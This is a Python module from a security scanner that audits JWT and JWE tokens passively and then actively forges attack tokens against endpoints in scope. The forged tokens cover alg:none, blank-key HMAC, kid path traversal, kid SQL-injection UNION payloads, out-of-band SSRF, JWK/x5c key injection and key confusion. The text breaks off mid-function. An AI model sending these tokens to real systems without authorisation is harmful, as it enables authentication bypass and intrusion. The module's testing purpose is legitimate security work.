"""JWT / JWE / Bearer, Cookie, Query & Safe-POST JWT detectors
(RFC 8725 + RFC 7515 + RFC 7797 + RFC 6750 + PortSwigger).

Passive (`detector_fn: passive` or default):
  - Covers id_token, Bearer JWTs, HTTP Cookie JWTs, JSON body JWTs, URL query JWTs,
    and 5-part JWE envelopes across User A/B flows.
  - Detects alg:none, RS/PS/ES/EdDSA algorithm confusion surface, ECDSA Psychic
    Signatures (CVE-2022-21449), jku/jwk/x5u/x5c/kid/crit/b64 header surfaces,
    JWE RSA1_5/zip risks, audience/nonce/exp/nbf/long-TTL/missing-jti/sensitive-claim
    audits, and URL query JWT leakage.

Active (`detector_fn: active`, scope-gated via SafeClient):
  - Tests Bearer, Cookie, Query-param, and non-mutation read/GraphQL POST JWS & JWE tokens.
  - alg:none & case variants (`None`, `NONE`, `nOnE`), stripped/blank signature, tampered
    claims keeping original signature, ECDSA Psychic Signature (r=0,s=0 DER + raw 64B),
    blank/empty HMAC key confusion, kid path traversal (`/dev/null`, `file:///dev/null`),
    kid SQLi (`UNION SELECT` controlled key) + OOB SSRF, ephemeral embedded RSA/EC/Ed25519
    JWK injection (CVE-2018-0114), self-signed x5c trust injection, active RFC 7515 `crit`
    extension bypass, jku/x5u OOB + `@` allowlist-bypass probing, JWKS + OIDC `jwks_uri`
    security audit (`d` private key / `oct` symmetric key leak, RSA <2048-bit), live
    RS/PS/ES/EdDSA->HS256 key confusion via JWKS & x5c PEM (CVE-2016-5431), expired &
    future-nbf replay verification, and JWE->alg:none/dir downgrades.
"""
from __future__ import annotations

import base64
from datetime import datetime, timedelta, timezone
import hashlib
import hmac
import json
import re
import time
from typing import Any
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from checks.base import CheckInput
from checks.common import (
    build_evidence,
    clean_req_headers,
    collect_flows,
    flatten_json_strings,
    hdr_map,
    parse_cookie_pairs,
)
from core.http import SafeClient
from core.models import Confidence, Finding, Severity
from engine.diff import _is_error_body

try:
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec, ed25519, padding, rsa
    from cryptography.hazmat.primitives.asymmetric.utils import decode_dss_signature
    from cryptography.x509.oid import NameOID
    _HAS_CRYPTO = True
except Exception:
    _HAS_CRYPTO = False

_JWT_3PART_RE = re.compile(r"^[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]*$")
_JWE_5PART_RE = re.compile(r"^[A-Za-z0-9_-]{8,}(?:\.[A-Za-z0-9_-]*){4}$")
_AUTH_MUTATION_PATH_RE = re.compile(
    r"(?i)/(login|signin|logout|signout|register|signup|token|oauth|callback|reset|"
    r"forgot|password|delete|remove|destroy|pay|checkout|transfer|upload|webhook)(/|$)"
)
_READ_POST_PATH_RE = re.compile(
    r"(?i)(search|query|lookup|fetch|get|detail|details|info|profile|me|user|list|"
    r"read|export|report|graphql|gql|verify|whoami)"
)
_SENSITIVE_CLAIM_KEYS = frozenset({
    "password", "passwd", "secret", "client_secret", "api_key", "apikey",
    "private_key", "otp", "pin", "ssn", "tax_id", "secret_answer",
})
_WEAK_ALGS = frozenset({"rs1", "ps1", "hs1", "es1", "rsa1_5"})
_JWKS_PATHS = (
    "/.well-known/jwks.json",
    "/jwks.json",
    "/oauth/jwks",
    "/api/.well-known/jwks.json",
    "/auth/.well-known/jwks.json",
)


def _finding(
    sig: dict[str, Any],
    title: str,
    severity: str,
    confidence: str,
    evidence: dict[str, Any],
    endpoint: str = "",
    notes: str = "",
    poc: str = "",
    *,
    fid: str | None = None,
    classification: str = "",
    methodology: str = "",
) -> Finding:
    ev = build_evidence(
        classification=classification or title,
        methodology=methodology or "jwt_security_audit",
        target=endpoint,
        remediation=(
            "Pin allowed verification algorithms server-side (reject alg:none, blank HMAC keys, and "
            "RSA/EC/EdDSA->HS256 key confusion); ignore untrusted jwk/jku/x5u/x5c/kid headers; enforce "
            "parameterized kid lookups, strict RFC 7515 crit rejection, and RFC 8725 exp/nbf/iss/aud checks."
        ),
        extra=evidence,
    )
    return Finding(
        id=fid or sig.get("id", "jwt"),
        title=title,
        category=sig.get("category", "jwt"),
        severity=severity,
        confidence=confidence,
        endpoint=endpoint,
        rfc9700_ref=sig.get("rfc9700_ref", "RFC 8725"),
        cve_examples=sig.get("cve_examples", []),
        evidence=ev,
        poc=poc,
        notes=notes,
    )


def _b64(obj: dict[str, Any]) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def _b64_bytes(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def _b64_int(val: int) -> str:
    length = max(1, (val.bit_length() + 7) // 8)
    return _b64_bytes(val.to_bytes(length, "big"))


def _decode_b64_json(seg: str) -> dict[str, Any] | None:
    try:
        obj = json.loads(base64.urlsafe_b64decode(seg + "=" * (-len(seg) % 4)))
        return obj if isinstance(obj, dict) else None
    except Exception:
        return None


def _decode_jwt_parts(tok: str) -> tuple[dict[str, Any], dict[str, Any]] | None:
    if not tok or tok.count(".") != 2:
        return None
    parts = tok.split(".")
    hdr = _decode_b64_json(parts[0])
    claims = _decode_b64_json(parts[1])
    if hdr is not None and claims is not None:
        return hdr, claims
    return None


def _decode_jwe_header(tok: str) -> dict[str, Any] | None:
    if not tok or tok.count(".") != 4:
        return None
    return _decode_b64_json(tok.split(".", 1)[0])


def _hs256_sign_bytes(hdr: dict[str, Any], claims: dict[str, Any], secret: bytes) -> str:
    signing_input = f"{_b64(hdr)}.{_b64(claims)}"
    sig = hmac.new(secret, signing_input.encode(), hashlib.sha256).digest()
    return f"{signing_input}.{_b64_bytes(sig)}"


def _hs256_sign(hdr: dict[str, Any], claims: dict[str, Any], secret: str) -> str:
    return _hs256_sign_bytes(hdr, claims, secret.encode())


def _jwk_rsa_to_pem_variants(jwk: dict[str, Any]) -> list[tuple[str, bytes]]:
    """Convert an RSA JWK `(n, e)` into SPKI & PKCS#1 PEM byte variants for RS->HS tests."""
    if not _HAS_CRYPTO or jwk.get("kty") != "RSA" or not jwk.get("n") or not jwk.get("e"):
        return []
    try:
        n_b = base64.urlsafe_b64decode(str(jwk["n"]) + "=" * (-len(str(jwk["n"])) % 4))
        e_b = base64.urlsafe_b64decode(str(jwk["e"]) + "=" * (-len(str(jwk["e"])) % 4))
        pub_num = rsa.RSAPublicNumbers(int.from_bytes(e_b, "big"), int.from_bytes(n_b, "big"))
        pub_key = pub_num.public_key()
        spki = pub_key.public_bytes(encoding=serialization.Encoding.PEM, format=serialization.PublicFormat.SubjectPublicKeyInfo)
        pkcs1 = pub_key.public_bytes(encoding=serialization.Encoding.PEM, format=serialization.PublicFormat.PKCS1)
        return [("spki_pem", spki), ("pkcs1_pem", pkcs1)]
    except Exception:
        return []


def _jwk_ec_to_pem_variants(jwk: dict[str, Any]) -> list[tuple[str, bytes]]:
    """Convert an EC P-256/384/521 JWK into SPKI PEM bytes for ES->HS key confusion."""
    if not _HAS_CRYPTO or jwk.get("kty") != "EC" or not jwk.get("x") or not jwk.get("y"):
        return []
    curves = {"P-256": ec.SECP256R1(), "P-384": ec.SECP384R1(), "P-521": ec.SECP521R1()}
    curve = curves.get(str(jwk.get("crv") or "P-256"))
    if curve is None:
        return []
    try:
        xb = base64.urlsafe_b64decode(str(jwk["x"]) + "=" * (-len(str(jwk["x"])) % 4))
        yb = base64.urlsafe_b64decode(str(jwk["y"]) + "=" * (-len(str(jwk["y"])) % 4))
        pub_num = ec.EllipticCurvePublicNumbers(int.from_bytes(xb, "big"), int.from_bytes(yb, "big"), curve)
        pub_key = pub_num.public_key()
        spki = pub_key.public_bytes(encoding=serialization.Encoding.PEM, format=serialization.PublicFormat.SubjectPublicKeyInfo)
        return [("ec_spki_pem", spki)]
    except Exception:
        return []


def _jwk_okp_to_pem_variants(jwk: dict[str, Any]) -> list[tuple[str, bytes]]:
    """Convert an Ed25519 (`kty=OKP`) JWK into SPKI PEM bytes for EdDSA->HS256 key confusion."""
    if not _HAS_CRYPTO or jwk.get("kty") != "OKP" or jwk.get("crv") != "Ed25519" or not jwk.get("x"):
        return []
    try:
        xb = base64.urlsafe_b64decode(str(jwk["x"]) + "=" * (-len(str(jwk["x"])) % 4))
        pub_key = ed25519.Ed25519PublicKey.from_public_bytes(xb)
        spki = pub_key.public_bytes(encoding=serialization.Encoding.PEM, format=serialization.PublicFormat.SubjectPublicKeyInfo)
        return [("ed25519_spki_pem", spki)]
    except Exception:
        return []


def _x5c_to_pem_variants(orig_hdr: dict[str, Any]) -> list[tuple[str, bytes]]:
    """Extract SPKI & PKCS#1 PEM public keys from base64 DER certificates in `x5c`."""
    if not _HAS_CRYPTO:
        return []
    x5c = orig_hdr.get("x5c")
    if not isinstance(x5c, list) or not x5c:
        return []
    out: list[tuple[str, bytes]] = []
    try:
        cert = x509.load_der_x509_certificate(base64.b64decode(str(x5c[0])))
        pub = cert.public_key()
        out.append(("x5c_spki_pem", pub.public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo)))
        if isinstance(pub, rsa.RSAPublicKey):
            out.append(("x5c_pkcs1_pem", pub.public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.PKCS1)))
    except Exception:
        pass
    return out


def _ephemeral_jwk_rs256_token(orig_hdr: dict[str, Any], claims: dict[str, Any], *, extra_hdr: dict[str, Any] | None = None) -> str | None:
    """Create a token signed with an ephemeral RSA private key and its embedded public JWK (CVE-2018-0114)."""
    if not _HAS_CRYPTO:
        return None
    try:
        priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        pub_nums = priv.public_key().public_numbers()
        hdr = dict(orig_hdr)
        hdr["alg"] = "RS256"
        hdr["jwk"] = {
            "kty": "RSA",
            "use": "sig",
            "alg": "RS256",
            "n": _b64_int(pub_nums.n),
            "e": _b64_int(pub_nums.e),
        }
        if extra_hdr:
            hdr.update(extra_hdr)
        signing_input = f"{_b64(hdr)}.{_b64(claims)}"
        sig = priv.sign(signing_input.encode(), padding.PKCS1v15(), hashes.SHA256())
        return f"{signing_input}.{_b64_bytes(sig)}"
    except Exception:
        return None


def _ephemeral_jwk_es256_token(orig_hdr: dict[str, Any], claims: dict[str, Any]) -> str | None:
    """Create a token signed with an ephemeral EC P-256 key and embedded EC JWK."""
    if not _HAS_CRYPTO:
        return None
    try:
        priv = ec.generate_private_key(ec.SECP256R1())
        pub_nums = priv.public_key().public_numbers()
        hdr = dict(orig_hdr)
        hdr["alg"] = "ES256"
        hdr["jwk"] = {
            "kty": "EC",
            "use": "sig",
            "crv": "P-256",
            "alg": "ES256",
            "x": _b64_bytes(pub_nums.x.to_bytes(32, "big")),
            "y": _b64_bytes(pub_nums.y.to_bytes(32, "big")),
        }
        signing_input = f"{_b64(hdr)}.{_b64(claims)}"
        der_sig = priv.sign(signing_input.encode(), ec.ECDSA(hashes.SHA256()))
        r, s = decode_dss_signature(der_sig)
        return f"{signing_input}.{_b64_bytes(r.to_bytes(32, 'big') + s.to_bytes(32, 'big'))}"
    except Exception:
        return None


def _ephemeral_jwk_eddsa_token(orig_hdr: dict[str, Any], claims: dict[str, Any]) -> str | None:
    """Create a token signed with an ephemeral Ed25519 key and embedded OKP JWK."""
    if not _HAS_CRYPTO:
        return None
    try:
        priv = ed25519.Ed25519PrivateKey.generate()
        raw_pub = priv.public_key().public_bytes(serialization.Encoding.Raw, serialization.PublicFormat.Raw)
        hdr = dict(orig_hdr)
        hdr["alg"] = "EdDSA"
        hdr["jwk"] = {
            "kty": "OKP",
            "use": "sig",
            "crv": "Ed25519",
            "alg": "EdDSA",
            "x": _b64_bytes(raw_pub),
        }
        signing_input = f"{_b64(hdr)}.{_b64(claims)}"
        sig = priv.sign(signing_input.encode())
        return f"{signing_input}.{_b64_bytes(sig)}"
    except Exception:
        return None


def _ephemeral_x5c_rs256_token(orig_hdr: dict[str, Any], claims: dict[str, Any]) -> str | None:
    """Embed a freshly generated self-signed X.509 cert in `x5c` and sign the token."""
    if not _HAS_CRYPTO:
        return None
    try:
        priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        now = datetime.now(timezone.utc)
        subj = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "janus-probe.invalid")])
        cert = (
            x509.CertificateBuilder()
            .subject_name(subj)
            .issuer_name(subj)
            .public_key(priv.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(now - timedelta(minutes=5))
            .not_valid_after(now + timedelta(days=1))
            .sign(priv, hashes.SHA256())
        )
        hdr = {k: v for k, v in orig_hdr.items() if k not in ("jwk", "jku", "x5u")}
        hdr["alg"] = "RS256"
        hdr["x5c"] = [base64.b64encode(cert.public_bytes(serialization.Encoding.DER)).decode("ascii")]
        signing_input = f"{_b64(hdr)}.{_b64(claims)}"
        sig = priv.sign(signing_input.encode(), padding.PKCS1v15(), hashes.SHA256())
        return f"{signing_input}.{_b64_bytes(sig)}"
    except Exception:
        return None


def _inspect_jwt(sig, header: dict, claims: dict, flow, source: str,
                 seen: set[tuple[str, str]]) -> list[Finding]:
    out: list[Finding] = []
    if not header and not claims:
        return out

    alg = str(header.get("alg") or "").lower()

    def _emit(key_tag: str, title: str, sev: str, conf: str, ev: dict, notes: str = ""):
        if (key_tag, source) in seen:
            return
        seen.add((key_tag, source))
        ev = dict(ev)
        ev["source"] = source
        out.append(_finding(
            sig, title, sev, conf, ev, endpoint=source, notes=notes,
            classification=f"Passive JWT Weakness ({key_tag})", methodology="passive_jwt_claim_header_audit",
        ))

    if alg == "none":
        _emit("alg_none", "JWT alg:none accepted", Severity.CRITICAL.value,
              Confidence.HIGH.value, {"header": header},
              "Token uses alg:none — signature not enforced")
    elif alg in _WEAK_ALGS:
        _emit("weak_alg", f"JWT/JWE uses weak/deprecated algorithm ({header.get('alg')})",
              Severity.HIGH.value, Confidence.HIGH.value, {"alg": header.get("alg"), "header": header},
              "SHA-1 or RSAES-PKCS1-v1_5 (Bleichenbacher oracle) is forbidden by RFC 8725 / FAPI.")

    if "enc" in header:
        _emit("jwe_present", "JWE encrypted token observed — test nested JWS / type confusion",
              Severity.INFO.value, Confidence.HIGH.value, {"header": header},
              "Test unwrapping JWE to an inner alg:none JWS, dir downgrade, or invalid-curve checks.")
        if "zip" in header:
            _emit("jwe_zip", f"JWE compression enabled (`zip={header.get('zip')}`)",
                  Severity.LOW.value, Confidence.HIGH.value, {"zip": header.get("zip"), "header": header},
                  "Compressing secrets prior to encryption introduces CRIME/BREACH ciphertext-length side-channels.")

    if alg.startswith(("rs", "ps")) and "enc" not in header:
        _emit("alg_conf", f"JWT {alg.upper()} — test HS256 algorithm confusion",
              Severity.HIGH.value, Confidence.LOW.value, {"header": header},
              f"{alg.upper()} in use; verify server rejects HS256 signed with the public key (CVE-2016-5431).")
    elif alg.startswith("es"):
        _emit("psychic_sig", f"JWT {alg.upper()} — test ECDSA Psychic Signature (CVE-2022-21449) & HS256 confusion",
              Severity.MEDIUM.value, Confidence.LOW.value, {"header": header},
              "Test r=0, s=0 zeroed ECDSA signature on Java 15-18 backends and HS256 key confusion.")
    elif alg == "eddsa":
        _emit("alg_conf_eddsa", "JWT EdDSA — test Ed25519->HS256 algorithm confusion & JWK injection",
              Severity.MEDIUM.value, Confidence.LOW.value, {"header": header},
              "Verify EdDSA verifier rejects symmetric HS256 or curve-type confusion with Ed25519 public bytes.")

    for h in ("jku", "jwk", "x5u", "x5c"):
        if h in header:
            _emit(f"hdr_{h}", f"JWT '{h}' header present — key-injection surface",
                  Severity.HIGH.value, Confidence.MEDIUM.value,
                  {"header_field": h, "value": header[h]},
                  f"{h} lets the token point at a key source — test attacker-controlled key (CVE-2018-0114).")

    if "kid" in header:
        _emit("hdr_kid", "JWT 'kid' present — test path traversal / SQLi / OOB SSRF",
              Severity.MEDIUM.value, Confidence.LOW.value, {"kid": header["kid"]},
              "kid feeds a key lookup — test ../../../../dev/null traversal, SQLi UNION SELECT, and OOB SSRF.")

    if "crit" in header:
        _emit("hdr_crit", f"JWT 'crit' header extension present ({header.get('crit')})",
              Severity.MEDIUM.value, Confidence.MEDIUM.value, {"crit": header.get("crit")},
              "RFC 7515 §4.1.11 requires rejecting unimplemented critical headers (CVE-2023-28155 pattern).")

    if header.get("b64") is False:
        _emit("hdr_b64_false", "JWT uses unencoded payload option (`b64:false`, RFC 7797)",
              Severity.MEDIUM.value, Confidence.MEDIUM.value, {"header": header},
              "Parsers ignoring b64:false may verify/parse mismatched signing inputs.")

    if claims:
        if flow.client_id and claims.get("aud") not in (None, flow.client_id) \
                and flow.client_id not in str(claims.get("aud", "")):
            _emit("aud_mismatch", "JWT audience mismatch (cross-service relay surface)", Severity.HIGH.value,
                  Confidence.MEDIUM.value, {"aud": claims.get("aud"), "client_id": flow.client_id})
        if flow.nonce and claims.get("nonce") and claims["nonce"] != flow.nonce:
            _emit("nonce_mismatch", "JWT nonce mismatch (replay surface)", Severity.HIGH.value,
                  Confidence.MEDIUM.value, {"sent": flow.nonce, "token": claims.get("nonce")})
        exp = claims.get("exp")
        now = time.time()
        if exp is None:
            _emit("no_exp", "JWT missing 'exp' claim (non-expiring token)",
                  Severity.MEDIUM.value, Confidence.MEDIUM.value, {"claims": list(claims.keys())},
                  "Token has no expiration claim — replayable indefinitely.")
        elif isinstance(exp, (int, float)) and exp < now:
            _emit("expired", "JWT already expired but was in use", Severity.MEDIUM.value,
                  Confidence.MEDIUM.value, {"exp": exp, "now": int(now)})
        elif isinstance(exp, (int, float)) and isinstance(claims.get("iat"), (int, float)) and (exp - claims["iat"]) > 86400 * 30:
            _emit("long_ttl", f"JWT excessive lifetime ({int((exp - claims['iat']) // 86400)} days)",
                  Severity.LOW.value, Confidence.HIGH.value, {"exp": exp, "iat": claims["iat"]},
                  "Long-lived bearer JWT widens replay window on token theft.")

        nbf = claims.get("nbf")
        if isinstance(nbf, (int, float)) and nbf > now + 60:
            _emit("nbf_future", "JWT with future 'nbf' claim observed in active request",
                  Severity.MEDIUM.value, Confidence.MEDIUM.value, {"nbf": nbf, "now": int(now)},
                  "Token used prior to its Not-Before timestamp.")

        if "jti" not in claims:
            _emit("no_jti", "JWT missing 'jti' token id (stateless replay surface)",
                  Severity.INFO.value, Confidence.LOW.value, {"claims": list(claims.keys())},
                  "Without jti tracking, stolen tokens remain valid until exp even after logout.")

        leaked_keys = [k for k in claims.keys() if str(k).lower() in _SENSITIVE_CLAIM_KEYS]
        if leaked_keys:
            _emit("sensitive_claim", f"Sensitive credential/PII claim keys inside plaintext JWT payload ({', '.join(leaked_keys)})",
                  Severity.MEDIUM.value, Confidence.HIGH.value, {"sensitive_keys": leaked_keys},
                  "JWS payloads are only Base64URL-encoded and readable by clients/logs.")

        for bound_k in ("cnf", "act", "actor"):
            if bound_k in claims:
                _emit(f"claim_{bound_k}", f"JWT contains `{bound_k}` proof/delegation claim — test binding/actor confusion",
                      Severity.INFO.value, Confidence.MEDIUM.value, {"claim": bound_k, "value": claims[bound_k]},
                      "Verify server enforces cnf thumbprint or delegated act chain authorization.")
    return out


def _extract_flow_jwts(flows: list[Any]) -> list[tuple[Any, str, str, str]]:
    """Extract `[(fr, token, transport, slot_name)]` across Bearer headers, Cookies, and Query params."""
    found: list[tuple[Any, str, str, str]] = []
    for fr in flows:
        rh = hdr_map(fr.req_headers)
        auth = rh.get("authorization", "")
        if auth.lower().startswith("bearer "):
            tok = auth.split(" ", 1)[1].strip()
            if _JWT_3PART_RE.match(tok):
                found.append((fr, tok, "bearer", ""))
        cookie_hdr = rh.get("cookie", "")
        if cookie_hdr:
            for ck, cv in parse_cookie_pairs(cookie_hdr):
                if cv.count(".") == 2 and cv.startswith("eyJ") and _JWT_3PART_RE.match(cv):
                    found.append((fr, cv, "cookie", ck))
        p = urlparse(fr.url or "")
        for qk, qv in parse_qsl(p.query, keep_blank_values=True):
            if qv.count(".") == 2 and qv.startswith("eyJ") and _JWT_3PART_RE.match(qv):
                found.append((fr, qv, "query", qk))
    return found


def _extract_flow_jwes(flows: list[Any]) -> list[tuple[Any, str, str, str]]:
    """Extract 5-part JWE tokens from Bearer headers and Cookies."""
    found: list[tuple[Any, str, str, str]] = []
    for fr in flows:
        rh = hdr_map(fr.req_headers)
        auth = rh.get("authorization", "")
        if auth.lower().startswith("bearer "):
            tok = auth.split(" ", 1)[1].strip()
            if _JWE_5PART_RE.match(tok):
                found.append((fr, tok, "bearer", ""))
        cookie_hdr = rh.get("cookie", "")
        if cookie_hdr:
            for ck, cv in parse_cookie_pairs(cookie_hdr):
                if cv.count(".") == 4 and cv.startswith("eyJ") and _JWE_5PART_RE.match(cv):
                    found.append((fr, cv, "cookie", ck))
    return found


def _is_safe_jwt_active_flow(fr) -> bool:
    """Allow 200 GET/HEAD and non-mutation read/GraphQL POST flows."""
    if fr.status != 200:
        return False
    m = (fr.method or "").upper()
    if m in ("GET", "HEAD"):
        return True
    if m != "POST":
        return False
    path = (fr.path or "").split("?", 1)[0]
    if _AUTH_MUTATION_PATH_RE.search(path):
        return False
    body = (fr.req_body or "").strip()
    if body.startswith("{"):
        try:
            obj = json.loads(body)
        except Exception:
            obj = None
        if isinstance(obj, dict):
            q = str(obj.get("query") or "")
            if q and not re.search(r"(?i)\bmutation\b", q):
                return True
            if _READ_POST_PATH_RE.search(path):
                return True
    return False


def run_passive(ci: CheckInput) -> list[Finding]:
    """Passive audit of id_token, Bearer/Cookie/JSON/Query JWTs, and 5-part JWEs."""
    out: list[Finding] = []
    seen: set[tuple[str, str]] = set()
    flow = ci.oauth_a
    if flow.id_token_header or flow.id_token_claims:
        out += _inspect_jwt(ci.signature, flow.id_token_header, flow.id_token_claims,
                            flow, "id_token", seen)
    for item in getattr(flow, "bearer_jwts", []) or []:
        out += _inspect_jwt(ci.signature, item.get("header") or {}, item.get("claims") or {},
                            flow, item.get("url") or item.get("source", "bearer"), seen)

    flows_a = collect_flows(ci)
    for fr, tok, transport, slot in _extract_flow_jwts(flows_a):
        if transport in ("cookie", "query"):
            dec = _decode_jwt_parts(tok)
            if dec:
                out += _inspect_jwt(ci.signature, dec[0], dec[1], flow, f"{transport}:{slot}@{fr.path}", seen)
            if transport == "query":
                ep = (fr.path or "").split("?")[0]
                if ("jwt_in_query", ep) not in seen:
                    seen.add(("jwt_in_query", ep))
                    out.append(_finding(
                        ci.signature, f"JWT transmitted in URL query parameter `{slot}` (RFC 6750 leakage)",
                        Severity.MEDIUM.value, Confidence.HIGH.value,
                        {"param": slot, "endpoint": ep}, endpoint=ep,
                        notes="URL-embedded JWTs leak via browser history, server logs, and Referer headers.",
                    ))

    # Inspect JSON request/response body JWTs not already extracted
    for fr in flows_a:
        for body_txt in (fr.req_body, fr.resp_body):
            if body_txt and "eyJ" in body_txt and "{" in body_txt:
                try:
                    parsed = json.loads(body_txt)
                except Exception:
                    continue
                for jk, jv in flatten_json_strings(parsed):
                    if _JWT_3PART_RE.match(jv):
                        dec = _decode_jwt_parts(jv)
                        if dec:
                            out += _inspect_jwt(ci.signature, dec[0], dec[1], flow, f"json:{jk}@{fr.path}", seen)

    # Check 5-part JWE tokens
    for fr, jwe_tok, transport, _ in _extract_flow_jwes(flows_a):
        ep = (fr.path or "").split("?")[0]
        hdr = _decode_jwe_header(jwe_tok) or {}
        if hdr:
            out += _inspect_jwt(ci.signature, hdr, {}, flow, f"jwe:{transport}@{ep}", seen)
        elif ("jwe_5part", ep) not in seen:
            seen.add(("jwe_5part", ep))
            out.append(_finding(
                ci.signature, "JWE (5-part) token in Authorization header",
                Severity.INFO.value, Confidence.HIGH.value, {"endpoint": ep},
                endpoint=ep, notes="Test nested JWS/alg:none type confusion."))
    return out


def _send_token(client, fr, transport: str, slot_name: str, base_hdrs: dict[str, str], test_tok: str, reason: str):
    h = dict(base_hdrs)
    url = fr.url
    if transport == "bearer":
        h["Authorization"] = f"Bearer {test_tok}"
    elif transport == "cookie":
        orig_ck = hdr_map(h).get("cookie", "")
        updated = "; ".join(
            f"{k}={test_tok if k == slot_name else v}"
            for k, v in parse_cookie_pairs(orig_ck)
        )
        h["Cookie"] = updated or f"{slot_name}={test_tok}"
    elif transport == "query":
        p = urlparse(fr.url)
        nq = [(k, test_tok if k == slot_name else v) for k, v in parse_qsl(p.query, keep_blank_values=True)]
        url = urlunparse(p._replace(query=urlencode(nq)))
    kw: dict[str, Any] = {"headers": h, "reason": reason}
    if (fr.method or "").upper() == "POST" and fr.req_body:
        kw["data"] = fr.req_body
    try:
        return client.request(fr.method, url, **kw)
    except Exception:
        return None


def _is_ok_200(r) -> bool:
    return r is not None and r.status_code == 200 and not _is_error_body(r.text or "")


def _tok_poc(transport: str, slot_name: str, test_tok: str) -> str:
    if transport == "bearer":
        return f"Authorization: Bearer {test_tok}"
    if transport == "cookie":
        return f"Cookie: {slot_name}={test_tok}"
    return f"Query param `{slot_name}={test_tok}`"


def _probe_kid_vectors(
    ci: CheckInput, send_fn, poc_fn, fr, orig_hdr: dict[str, Any],
    claims: dict[str, Any], transport: str, sig_not_verified: bool,
) -> list[Finding]:
    """Probe kid path traversal (/dev/null), SQLi UNION SELECT key override, and OOB SSRF."""
    out: list[Finding] = []
    if "kid" not in orig_hdr:
        return out

    trav_paths = ["../../../../dev/null"]
    if not sig_not_verified:
        trav_paths.extend(["file:///dev/null", "..\\..\\..\\..\\dev\\null"])
    for trav in trav_paths:
        kid_hdr = dict(orig_hdr)
        kid_hdr["alg"] = "HS256"
        kid_hdr["kid"] = trav
        kid_tok = _hs256_sign(kid_hdr, claims, "")
        if _is_ok_200(send_fn(kid_tok, f"jwt_active:kid_trav:{trav}")):
            out.append(_finding(
                ci.signature, f"JWT kid path traversal ({trav}) accepted",
                Severity.CRITICAL.value, Confidence.HIGH.value,
                {"url": fr.url, "kid": trav, "transport": transport},
                endpoint=fr.path, poc=poc_fn(kid_tok),
                classification="JWT kid Path Traversal", methodology="active_kid_dev_null_probe",
                notes="Server verified HS256 using /dev/null (empty key) via kid traversal.",
            ))
            break

    if not sig_not_verified:
        sqli_secret = "janus_sqli_key"
        for sqli_kid in (f"' UNION SELECT '{sqli_secret}'-- -", f"1' UNION SELECT '{sqli_secret}'#"):
            sq_hdr = dict(orig_hdr)
            sq_hdr["alg"] = "HS256"
            sq_hdr["kid"] = sqli_kid
            sq_tok = _hs256_sign(sq_hdr, claims, sqli_secret)
            if _is_ok_200(send_fn(sq_tok, "jwt_active:kid_sqli")):
                out.append(_finding(
                    ci.signature, "JWT kid SQL Injection key override confirmed",
                    Severity.CRITICAL.value, Confidence.HIGH.value,
                    {"url": fr.url, "kid_payload": sqli_kid, "transport": transport},
                    endpoint=fr.path, poc=poc_fn(sq_tok),
                    classification="JWT kid SQL Injection Key Override", methodology="active_kid_sqli_union_key_probe",
                    notes="Backend constructed an unparameterized SQL query from `kid`, verifying our UNION-injected HMAC secret.",
                ))
                break

        oob = getattr(ci.ctx, "oob", None)
        if oob and oob.active:
            oob_url, oob_tok = oob.generate_url("jwt_kid")
            ko_hdr = dict(orig_hdr)
            ko_hdr["alg"] = "HS256"
            ko_hdr["kid"] = f"{oob_url}/key.pem"
            ko_tok = _hs256_sign(ko_hdr, claims, "")
            send_fn(ko_tok, "jwt_active:oob_kid")
            hits = oob.poll_token(oob_tok)
            if hits:
                out.append(_finding(
                    ci.signature, "JWT 'kid' triggered Out-of-Band HTTP fetch (SSRF)",
                    Severity.HIGH.value, Confidence.HIGH.value,
                    {"url": fr.url, "oob_url": oob_url, "hits": len(hits)},
                    endpoint=fr.path, poc=poc_fn(ko_tok),
                    classification="JWT kid Remote Fetch (SSRF)", methodology="active_oob_kid_ssrf_probe",
                    notes="Server resolved HTTP URL supplied inside JWT `kid` parameter.",
                ))
    return out


def _audit_jwks_keys(ci: CheckInput, jwks_url: str, keys_list: list[Any], jwks_audit_done: set[str]) -> list[Finding]:
    """Audit public JWKS entries for leaked private scalar `d`, symmetric `oct` keys, or weak RSA modulus."""
    out: list[Finding] = []
    if jwks_url in jwks_audit_done:
        return out
    jwks_audit_done.add(jwks_url)
    for idx, jwk in enumerate(keys_list[:8]):
        if not isinstance(jwk, dict):
            continue
        if "d" in jwk and jwk.get("d"):
            out.append(_finding(
                ci.signature, f"JWKS exposed private key scalar (`d`) at {urlparse(jwks_url).path}",
                Severity.CRITICAL.value, Confidence.HIGH.value,
                {"jwks_url": jwks_url, "kid": jwk.get("kid", idx), "kty": jwk.get("kty")},
                endpoint=urlparse(jwks_url).path,
                classification="JWKS Private Key Material Exposure", methodology="passive_jwks_material_audit",
                notes="Public JWKS endpoint included private key field `d` — allows forging valid signatures directly.",
            ))
        if jwk.get("kty") == "oct" and jwk.get("k"):
            out.append(_finding(
                ci.signature, f"JWKS exposed symmetric HMAC secret (`kty=oct`) at {urlparse(jwks_url).path}",
                Severity.CRITICAL.value, Confidence.HIGH.value,
                {"jwks_url": jwks_url, "kid": jwk.get("kid", idx)},
                endpoint=urlparse(jwks_url).path,
                classification="JWKS Symmetric Secret Exposure", methodology="passive_jwks_material_audit",
                notes="Public JWKS endpoint leaked a symmetric `oct` signing key.",
            ))
        if jwk.get("kty") == "RSA" and jwk.get("n"):
            try:
                nb = base64.urlsafe_b64decode(str(jwk["n"]) + "=" * (-len(str(jwk["n"])) % 4))
                bits = len(nb) * 8
                if 0 < bits < 2048:
                    out.append(_finding(
                        ci.signature, f"JWKS exposes weak {bits}-bit RSA key (<2048 bits)",
                        Severity.HIGH.value, Confidence.HIGH.value,
                        {"jwks_url": jwks_url, "rsa_bits": bits, "kid": jwk.get("kid", idx)},
                        endpoint=urlparse(jwks_url).path,
                        classification="Weak RSA Key Size in JWKS", methodology="passive_jwks_material_audit",
